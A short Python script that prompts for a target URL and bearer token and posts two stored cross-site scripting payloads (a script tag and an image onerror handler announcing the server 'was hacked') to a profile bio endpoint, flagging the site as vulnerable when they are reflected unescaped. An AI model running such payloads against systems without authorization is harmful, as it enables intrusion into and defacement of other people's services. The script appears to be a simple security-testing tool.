
import requests

base_url = input("enter a utl :: ")
base_token = input("enter a token :: ")


payloads = [
    {"payload": "<script>alert('server was hacked by xss by chokey')</script>", "type": "script-tag"},
    {"payload": "<img src=x onerror=\"alert('server was hacked by xss by chokey')\">", "type": "event-handler"}
]


def test_stored(base_url, token, payload):
    results = []
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    for p in payloads:
        res = requests.post(f"{base_url}/api/auth/bio", headers=headers, json={"bio": p["payload"]})
        print("RAW RESPONSE:", res.text)
        is_vuln = p["payload"] in res.text
        results.append({"payload": p["payload"], "type": p["type"], "vulnerable": is_vuln})
    return results
my_results = test_stored(base_url, base_token, payloads)
print(my_results)

